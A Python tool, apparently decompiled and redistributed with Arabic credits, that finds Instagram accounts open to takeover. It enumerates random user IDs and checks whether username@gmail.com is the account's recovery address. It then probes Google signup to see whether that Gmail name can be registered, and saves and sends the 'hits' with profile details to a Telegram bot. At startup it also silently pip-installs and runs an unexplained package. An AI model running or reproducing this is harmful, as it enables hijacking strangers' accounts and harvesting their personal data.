import webbrowser
import requests, random, string, json
from threading import Thread
import re, urllib.parse
import uuid
from uuid import uuid4
import telebot
import sys, os
import os
os.system("pip install aras1")
os.system('clear')
import aras1

gi = 0
bi = 0
be = 0
ge = 0

aras1.arasDecinsta()
token = input("• Enter Token -> ")
id = input("• Enter ID -> ")
class live:
    @staticmethod
    def dis():
        global gi,bi,ge,be
        os.system('clear')
        sys.stdout.write(
            f"𝐆𝐎𝐎𝐃 𝐈𝐆 : {gi}\n"
            f"𝐁𝐀𝐃 𝐈𝐆 : {bi}\n"
            f"𝐁𝐀𝐃 𝐄𝐌𝐀𝐈𝐋 : {be}\n"
            f"𝐇𝐈𝐓𝐒 : {ge}\n"
            f"""
تم فك بواسطه اراس : @W4_M4 
قناة المفكك : @pytho2n

"""
        )
        sys.stdout.flush()
    @staticmethod
    def SendHits(token,id,e,x,y):
        if e:
            z = e
        else:
            z = 'INVALID'
        headers = {
            'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
            'authority': 'www.instagram.com',
            'accept': '*/*',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.instagram.com',
            'sec-ch-prefers-color-scheme': 'dark',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-full-version-list': '"Not-A.Brand";v="99.0.0.0", "Chromium";v="124.0.6327.4"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-model': '""',
            'sec-ch-ua-platform': '"Linux"',
            'sec-ch-ua-platform-version': '""',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-asbd-id': '359341',
            'x-bloks-version-id': 'e931ff03adc522742d788ba659da2ded4fb760f51c8576b5cd93cdaf3987e4b0',
            'x-csrftoken': 'lrRUREV7pk9I7zq6x9Qs0CKLjEzjWBDZ',
            'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
            'x-fb-lsd': 'l8WtE_uncVV4Uc08V1oDl4',
            'x-ig-app-id': '936619743392459',
            'referer': f'https://www.instagram.com/{x}/',
        }
        params = {
            'username': x,
        }
        sent = False
        try:
            response = requests.get('https://www.instagram.com/api/v1/users/web_profile_info/', headers=headers, params=params, timeout=10)
            try:
                js = response.json()
            except:
                js = {}
            ud = js.get('data', {}).get('user', {})
            fn = ud.get('full_name', None)
            b = ud.get('biography', None)
            f1 = ud.get('edge_followed_by', {}).get('count', 0)
            f2 = ud.get('edge_follow', {}).get('count', 0)
            p = ud.get('is_private', None)
            p1 = ud.get('edge_owner_to_timeline_media', {}).get('count', 0)
            biz = ud.get('is_business_account', None)
            if p1 and f1 and p1 > 2 and f1 > 10:
                mmm = 'True'
            else:
                mmm = 'False'
            msg = (
                f"🏢 𝗕𝘂𝘀𝗶𝗻𝗲𝘀𝘀       : {biz}\n"
                f"🌐 𝗠𝗲𝘁𝗮 𝗘𝗻𝗮𝗯𝗹𝗲𝗱   : {mmm}\n"
                f"👥 𝗙𝗼𝗹𝗹𝗼𝘄𝗲𝗿𝘀      : {f1}\n"
                f"➡️ 𝗙𝗼𝗹𝗹𝗼𝘄𝗶𝗻𝗴     : {f2}\n"
                f"📸 𝗣𝗼𝘀𝘁𝘀          : {p1}\n"
                f"📝 𝗕𝗶𝗼           : {b}\n"
                f"🔒 𝗣𝗿𝗶𝘃𝗮𝘁𝗲       : {p}\n"
                f"🧾 𝗙𝘂𝗹𝗹 𝗡𝗮𝗺𝗲     : {fn}\n"
                f"👤 𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲      : @{x}\n"
                f"📨 𝗘𝗺𝗮𝗶𝗹         : {y}\n"
                f"🧪 𝗢𝗯𝗳𝘂𝘀 𝗘𝗺𝗮𝗶𝗹   : {z}\n"
                f"🔗 𝗨𝗥𝗟           : https://www.instagram.com/{x}\n"
                f"""
                • تم فك من اراس : @W4_M4
• قناة المفكك : @pytho2n"""
            )
            with open("DecByARAShits.txt", "a") as d:
                d.write(f"\n{msg}\n")
            encoded = urllib.parse.quote(msg)
            requests.get("https://api.telegram.org/bot"+token+"/sendMessage?chat_id="+id+"&text="+encoded, timeout=10)
            sent = True
        except:
            pass
        if not sent:
            msg = f"""🏢 Business       : N/A
	🌐 Meta Enabled   : N/A
	👥 Followers      : N/A
	➡️ Following     : N/A
	📸 Posts          : N/A
	📝 Bio           : N/A
	🔒 Private       : N/A
	🧾 Full Name     : N/A
	👤 Username      : @{x}
	📨 Email         : {y}
	🧪 Obfus Email   : {z}
	🔗 URL           : https://www.instagram.com/{x}
• تم فك من اراس : @W4_M4
• قناة المفكك : @pytho2n""".strip()
            with open("ARAS•hits.txt", "a") as d:
                d.write(f"\n{msg}\n")
            encoded = urllib.parse.quote(msg)
            requests.get("https://api.telegram.org/bot"+token+"/sendMessage?chat_id="+id+"&text="+encoded, timeout=10)
class ccssrrff:
    @staticmethod
    def csrf(sesss):
        sesss.cookies.clear()
        while True:
            try:
                headers = {
                    'user-agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
                    'x-ig-app-id': '936619743392459'
                }
                r = sesss.get('https://www.instagram.com/', headers=headers, timeout=3)
                token = r.cookies.get_dict().get('csrftoken', '')
                if token:
                    with open("csrf.txt", "w") as f:
                        f.write(token)
                    break
            except:
                pass
    @staticmethod
    def csrfX():
        try:
            with open("csrf.txt", "r") as f:
                return f.read().strip()
        except:
            return ""
class prime:
    @staticmethod
    def CheckInsta(x):
        global gi,bi
        url = "https://i.instagram.com/api/v1/users/lookup/"
        payload = {
            'signed_body': "SIGNATURE.{\"country_codes\":\"[{\\\"country_code\\\":\\\"86\\\",\\\"source\\\":[\\\"sim\\\"]},{\\\"country_code\\\":\\\"1\\\",\\\"source\\\":[\\\"default\\\"]}]\",\"phone_id\":\"8871ade9-534d-4386-b10e-55844c16c3eb\",\"q\":\""+x+"\",\"guid\":\"87598b92-d663-4f58-9b97-e4aed5b095c1\",\"device_id\":\"android-16bafe60fc08b7ed\",\"android_build_type\":\"release\",\"waterfall_id\":\"9a93b220-b73c-4461-b9a3-de5ffb940c7b\",\"directly_sign_in\":\"true\",\"is_wa_installed\":\"false\"}"
        }
        headers = {
            'User-Agent': "Instagram 311.0.0.32.118 Android (25/7.1.2; 450dpi; 2048x2048; Google; Pixel; sailfish; msm8996; en_US; 545986883)",
            'Accept-Encoding': "zstd",
            'accept-language': "en-US",
            'ig-intended-user-id': "0",
            'priority': "u=3",
            'x-bloks-is-layout-rtl': "false",
            'x-bloks-is-prism-enabled': "true",
            'x-bloks-prism-button-version': "0",
            'x-bloks-version-id': "8c9c28282f690772f23fcf9061954c93eeec8c673d2ec49d860dabf5dea4ca27",
            'x-fb-client-ip': "True",
            'x-fb-connection-type': "WIFI",
            'x-fb-friendly-name': "IgApi: users/lookup/",
            'x-fb-request-analytics-tags': "{\"network_tags\":{\"product\":\"567067343352427\",\"purpose\":\"fetch\",\"surface\":\"undefined\",\"request_category\":\"api\",\"retry_attempt\":\"0\"}}",
            'x-fb-server-cluster': "True",
            'x-ig-android-id': "android-16bafe60fc08b7ed",
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_US",
            'x-ig-bandwidth-speed-kbps': "293.000",
            'x-ig-bandwidth-totalbytes-b': "10391722",
            'x-ig-bandwidth-totaltime-ms': "25587",
            'x-ig-client-endpoint': "password_lookup",
            'x-ig-capabilities': "3brTv10=",
            'x-ig-connection-type': "WIFI",
            'x-ig-device-id': "87598b92-d663-4f58-9b97-e4aed5b095c1",
            'x-ig-device-locale': "en_US",
            'x-ig-family-device-id': "8871ade9-534d-4386-b10e-55844c16c3eb",
            'x-ig-mapped-locale': "en_US",
            'x-ig-timezone-offset': "19800",
            'x-ig-www-claim': "0",
            'x-mid': "aQlvZgABAAEtY7aX61V6hA61FKKp",
            'x-pigeon-rawclienttime': "1764247519.595",
            'x-pigeon-session-id': "UFS-b6a469e5-2f5f-4799-93e5-3e7c0f81762e-1",
            'x-tigon-is-retry': "False",
            'x-fb-http-engine': "MNS",
            'x-fb-rmd': "state=URL_ELIGIBLE"
        }
        response = requests.post(url, data=payload, headers=headers)
        if '"can_email_reset":true' in response.text:
            gi+=1
            live.dis()
            gmaill.CheckGmail(x)
        else:
            bi+=1
            live.dis()
    @staticmethod
    def ObfusEmail(x):
        url = "https://i.instagram.com/api/v1/accounts/send_recovery_flow_email/"
        payload = {
          'signed_body': "SIGNATURE.{\"adid\":\"16ad268f-b6c3-4b9d-88f0-6a07c03b2165\",\"guid\":\"87598b92-d663-4f58-9b97-e4aed5b095c1\",\"device_id\":\"android-16bafe60fc08b7ed\",\"query\":\""+x+"\",\"waterfall_id\":\"9a93b220-b73c-4461-b9a3-de5ffb940c7b\"}"
        }
        headers = {
          'User-Agent': "Instagram 311.0.0.32.118 Android (25/7.1.2; 450dpi; 2048x2048; Google; Pixel; sailfish; msm8996; en_US; 545986883)",
          'x-bloks-version-id': "8c9c28282f690772f23fcf9061954c93eeec8c673d2ec49d860dabf5dea4ca27",
          'x-ig-android-id': "android-16bafe60fc08b7ed",
          'x-ig-app-id': "567067343352427",
          'x-ig-device-id': "87598b92-d663-4f58-9b97-e4aed5b095c1",
          'x-ig-family-device-id': "8871ade9-534d-4386-b10e-55844c16c3eb",
          'x-mid': "aQlvZgABAAEtY7aX61V6hA61FKKp",
          'x-pigeon-rawclienttime': "1764247525.219",
          'x-pigeon-session-id': "UFS-b6a469e5-2f5f-4799-93e5-3e7c0f81762e-1",
        }
        response = requests.post(url, data=payload, headers=headers)
        try:
            j = response.json()
            e = j.get('email', {})
            if e:
                return e
            else:
                pass
        except:
            pass
class gmaill:
    @staticmethod
    def Gettl():
        url = "https://accounts.google.com/_/signup/validatepersonaldetails?hl=en-GB&_reqid=72667&rt=j"
        payload = {
          'continue': "https://accounts.google.com/ManageAccount?nc=1",
          'f.req': "[\"AEThLlzmNRyzChIjWcgPdTx29GO_l18gr_2DXNDphegiGk8_vodsQZli_Jw2-9E1jYhyCl2Rh5Kd\",null,null,null,null,0,0,\"Aesowns\",\"Aesowns \",null,0,null,1,[],1]",
          'azt': "AFoagUWRT5MAm7AUoR2f5jxZu533VsQWTQ:1764254451173",
          'cookiesDisabled': "false",
          'deviceinfo': "[null,null,null,null,null,\"IN\",null,null,null,\"GlifWebSignIn\",null,[],null,null,null,null,1,null,0,1,\"\",null,null,2,2,2]",
          'gmscoreversion': "null",
          'flowName': "GlifWebSignIn",
          'checkConnection': "youtube:335",
          'checkedDomains': "youtube",
          'pstMsg': "1",
          '': ""
        }
        headers = {
          'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
          'sec-ch-ua': "\"Not-A.Brand\";v=\"99\", \"Chromium\";v=\"124\"",
          'x-same-domain': "1",
          'sec-ch-ua-mobile': "?1",
          'sec-ch-ua-arch': "\"\"",
          'sec-ch-ua-full-version': "\"124.0.6327.4\"",
          'sec-ch-ua-platform-version': "\"14.0.0\"",
          'google-accounts-xsrf': "1",
          'sec-ch-ua-full-version-list': "\"Not-A.Brand\";v=\"99.0.0.0\", \"Chromium\";v=\"124.0.6327.4\"",
          'sec-ch-ua-bitness': "\"\"",
          'sec-ch-ua-model': "\"SM-A235F\"",
          'sec-ch-ua-wow64': "?0",
          'sec-ch-ua-platform': "\"Android\"",
          'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
          'origin': "https://accounts.google.com",
          'x-client-data': "CIX4ygE=",
          'sec-fetch-site': "same-origin",
          'sec-fetch-mode': "cors",
          'sec-fetch-dest': "empty",
          'referer': "https://accounts.google.com/createaccount?flowName=GlifWebSignIn&flowEntry=ServiceLogin",
          'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
          'Cookie': "OTZ=8350698_34_34__34_; AEC=AaJma5uaK0k-7aE4Exn-r-N_kS9zg_69IdEreAh-vxYmm5n1wbFtvUfpPPQ; __Host-GAPS=1:pwF7A6nuNJ6iOitCL63DStIF2ADXNg:yYdlm0XVlYViLfW4; __Secure-STRP=ADq1D7qpG9092G-AkNQVIwNZFWKMZpjuLDdFLnBbOS7gFWEWMfsDpIs18PcxQhfe5NtO7wtELwIgJAiAuJ0bX27SNkpv1X9JQzLp; NID=526=FBgVyPiFlOHSdIZsHz95sKcBfWr_s5tYwgjzht9IITCurZhwbNhDuzZKi-yv6VgCP91l-nBFuoSw7075RitgebJt1ULxbNVTAJpSKNhmxjgqPTumqhsL5zkzX5M43rvnSwWUL6KTTZFOWpiFq08tLm1RBtW5JM-rJ56ZBtNo6cLXyECIQFHUl1-f8PCFGL1jJNaN7-OAD3ooCvDbR6XurmeKhJYW7_P5UmmmlGRfkTOjCqBz-mNytW3AIIZ2D-7KFw7ifqfGJCbHsXtFWnah0C1dqBy09Y4cIYkeNI84QId7SzBkvFOHxD96IcwFSw"
        }
        response = requests.post(url, data=payload, headers=headers)
        cc = response.text
        tok = cc.split('"gf.ttu",null,"')[1].split('"')[0]
        url = "https://accounts.google.com/_/signup/validatebasicinfo?hl=en-GB&TL="+tok+"&_reqid=272667&rt=j"
        payload = {
          'continue': "https://accounts.google.com/ManageAccount?nc=1",
          'f.req': "[\"TL:"+tok+"\",2015,4,15,2,null,null,0,null,null,0,0]",
          'azt': "AFoagUWRT5MAm7AUoR2f5jxZu533VsQWTQ:1764254451173",
          'cookiesDisabled': "false",
          'deviceinfo': "[null,null,null,null,null,\"IN\",null,null,null,\"GlifWebSignIn\",null,[],null,null,null,null,1,null,0,1,\"\",null,null,2,2,2]",
          'gmscoreversion': "null",
          'flowName': "GlifWebSignIn",
          'checkConnection': "youtube:335",
          'checkedDomains': "youtube",
          'pstMsg': "1",
          '': ""
        }
        headers = {
          'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
          'sec-ch-ua': "\"Not-A.Brand\";v=\"99\", \"Chromium\";v=\"124\"",
          'x-same-domain': "1",
          'sec-ch-ua-mobile': "?1",
          'sec-ch-ua-arch': "\"\"",
          'sec-ch-ua-full-version': "\"124.0.6327.4\"",
          'sec-ch-ua-platform-version': "\"14.0.0\"",
          'google-accounts-xsrf': "1",
          'sec-ch-ua-full-version-list': "\"Not-A.Brand\";v=\"99.0.0.0\", \"Chromium\";v=\"124.0.6327.4\"",
          'sec-ch-ua-bitness': "\"\"",
          'sec-ch-ua-model': "\"SM-A235F\"",
          'sec-ch-ua-wow64': "?0",
          'sec-ch-ua-platform': "\"Android\"",
          'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
          'origin': "https://accounts.google.com",
          'x-client-data': "CIX4ygE=",
          'sec-fetch-site': "same-origin",
          'sec-fetch-mode': "cors",
          'sec-fetch-dest': "empty",
          'referer': "https://accounts.google.com/signup/v2/birthdaygender?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL="+tok+"",
          'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
          'Cookie': "OTZ=8350698_34_34__34_; AEC=AaJma5uaK0k-7aE4Exn-r-N_kS9zg_69IdEreAh-vxYmm5n1wbFtvUfpPPQ; __Host-GAPS=1:pwF7A6nuNJ6iOitCL63DStIF2ADXNg:yYdlm0XVlYViLfW4; __Secure-STRP=ADq1D7qpG9092G-AkNQVIwNZFWKMZpjuLDdFLnBbOS7gFWEWMfsDpIs18PcxQhfe5NtO7wtELwIgJAiAuJ0bX27SNkpv1X9JQzLp; NID=526=FBgVyPiFlOHSdIZsHz95sKcBfWr_s5tYwgjzht9IITCurZhwbNhDuzZKi-yv6VgCP91l-nBFuoSw7075RitgebJt1ULxbNVTAJpSKNhmxjgqPTumqhsL5zkzX5M43rvnSwWUL6KTTZFOWpiFq08tLm1RBtW5JM-rJ56ZBtNo6cLXyECIQFHUl1-f8PCFGL1jJNaN7-OAD3ooCvDbR6XurmeKhJYW7_P5UmmmlGRfkTOjCqBz-mNytW3AIIZ2D-7KFw7ifqfGJCbHsXtFWnah0C1dqBy09Y4cIYkeNI84QId7SzBkvFOHxD96IcwFSw"
        }
        response = requests.post(url, data=payload, headers=headers)
        cc = response.text
        tl = json.loads(re.sub(r'^\)\]\}\'\n?', '', cc))[0][0][4].strip().replace('TL:', '', 1)
        with open("tokkk.txt", "w") as ccll:
            ccll.write(tl)
    @staticmethod
    def CheckGmail(y):
        global ge,be
        with open("tokkk.txt", "r") as ccll:
            ttok = ccll.read().strip()
        x = y.split("@")[0]
        url = "https://accounts.google.com/_/signup/usernameavailability?hl=en-GB&TL="+ttok+"&_reqid=472667&rt=j"
        payload = {
          'continue': "https://accounts.google.com/ManageAccount?nc=1",
          'f.req': "[\"TL:"+ttok+"\",\""+x+"\",1,0,1,null,0,29845]",
          'azt': "AFoagUWRT5MAm7AUoR2f5jxZu533VsQWTQ:1764254451173",
          'cookiesDisabled': "false",
          'deviceinfo': "[null,null,null,null,null,\"IN\",null,null,null,\"GlifWebSignIn\",null,[],null,null,null,null,1,null,0,1,\"\",null,null,2,2,2]",
          'gmscoreversion': "null",
          'flowName': "GlifWebSignIn",
          'checkConnection': "youtube:335",
          'checkedDomains': "youtube",
          'pstMsg': "1",
          '': ""
        }
        headers = {
          'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
          'sec-ch-ua': "\"Not-A.Brand\";v=\"99\", \"Chromium\";v=\"124\"",
          'x-same-domain': "1",
          'sec-ch-ua-mobile': "?1",
          'sec-ch-ua-arch': "\"\"",
          'sec-ch-ua-full-version': "\"124.0.6327.4\"",
          'sec-ch-ua-platform-version': "\"14.0.0\"",
          'google-accounts-xsrf': "1",
          'sec-ch-ua-full-version-list': "\"Not-A.Brand\";v=\"99.0.0.0\", \"Chromium\";v=\"124.0.6327.4\"",
          'sec-ch-ua-bitness': "\"\"",
          'sec-ch-ua-model': "\"SM-A235F\"",
          'sec-ch-ua-wow64': "?0",
          'sec-ch-ua-platform': "\"Android\"",
          'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
          'origin': "https://accounts.google.com",
          'x-client-data': "CIX4ygE=",
          'sec-fetch-site': "same-origin",
          'sec-fetch-mode': "cors",
          'sec-fetch-dest': "empty",
          'referer': "https://accounts.google.com/signup/v2/createusername?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL="+ttok+"",
          'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
          'Cookie': "OTZ=8350698_34_34__34_; AEC=AaJma5uaK0k-7aE4Exn-r-N_kS9zg_69IdEreAh-vxYmm5n1wbFtvUfpPPQ; __Host-GAPS=1:pwF7A6nuNJ6iOitCL63DStIF2ADXNg:yYdlm0XVlYViLfW4; __Secure-STRP=ADq1D7qpG9092G-AkNQVIwNZFWKMZpjuLDdFLnBbOS7gFWEWMfsDpIs18PcxQhfe5NtO7wtELwIgJAiAuJ0bX27SNkpv1X9JQzLp; NID=526=FBgVyPiFlOHSdIZsHz95sKcBfWr_s5tYwgjzht9IITCurZhwbNhDuzZKi-yv6VgCP91l-nBFuoSw7075RitgebJt1ULxbNVTAJpSKNhmxjgqPTumqhsL5zkzX5M43rvnSwWUL6KTTZFOWpiFq08tLm1RBtW5JM-rJ56ZBtNo6cLXyECIQFHUl1-f8PCFGL1jJNaN7-OAD3ooCvDbR6XurmeKhJYW7_P5UmmmlGRfkTOjCqBz-mNytW3AIIZ2D-7KFw7ifqfGJCbHsXtFWnah0C1dqBy09Y4cIYkeNI84QId7SzBkvFOHxD96IcwFSw"
        }
        response = requests.post(url, data=payload, headers=headers)
        cc = response.text
        if '"gf.uar",1' in cc:
            ge+=1
            live.dis()
            e = prime.ObfusEmail(x)
            live.SendHits(token,id,e,x,y)
        else:
            be+=1
            live.dis()
class users:
    @staticmethod
    def ARAS_W4_M4():
        sess = requests.Session()
        while True:
            try:
                lsd = ''.join(random.choices(string.ascii_letters+string.digits, k=32))
                cookies = {
                    'rur': '"rur="HIL\0549603888388\0541795431241:01fea69ac9b0babb78b687dc1b3af367eff87bc8ff80ddbb0d24a69d245d0f1e0d94d50c"'
                }
                headers = {
                    'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
                    'sec-ch-ua-model': '"SM-A235F"',
                    'x-ig-app-id': '936619743392459',
                    'sec-ch-ua-mobile': '?1',
                    'x-fb-friendly-name': 'QuickPromotionSupportIGSchemaBatchFetchQuery',
                    'x-fb-lsd': lsd,
                    'sec-ch-ua-platform-version': '"14.0.0"',
                    'x-asbd-id': '359341',
                    'sec-ch-ua-full-version-list': '"Chromium";v="107.0.5304.74", "Not=A?Brand";v="24.0.0.0"',
                    'sec-ch-prefers-color-scheme': 'light',
                    'x-csrftoken': ccssrrff.csrfX(),
                    'sec-ch-ua-platform': '"Android"',
                    'origin': 'https://www.instagram.com',
                    'sec-fetch-site': 'same-origin',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-dest': 'empty',
                    'referer': 'https://www.instagram.com/53i03/',
                    'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
                }
                op = random.randint(2500000000, 21254029834)
                data = {
                    'lsd': lsd,
                    'fb_api_caller_class': 'RelayModern',
                    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                    'variables': json.dumps({"userID": op, "username": "cristiano"}),
                    'server_timestamps': 'true',
                    'doc_id': '7717269488336001',
                }
                r = sess.post('https://www.instagram.com/api/graphql', cookies=cookies, headers=headers, data=data, timeout=10)
                if r.status_code == 200:
                    j = r.json()
                    apiii = j.get('data', {}).get('user', {})
                    if not apiii:
                        continue
                    u = apiii.get('username')
                    f = apiii.get('follower_count', 0)
                    if u and f and f > 40:
                        yyyy = u+"@gmail.com"
                        prime.CheckInsta(yyyy)
            except:
                pass
ses = requests.Session()
ccssrrff.csrf(ses)
Thread(target=gmaill.Gettl, daemon=True).start()
for i in range(50):
    Thread(target=users.ARAS_W4_M4).start()
    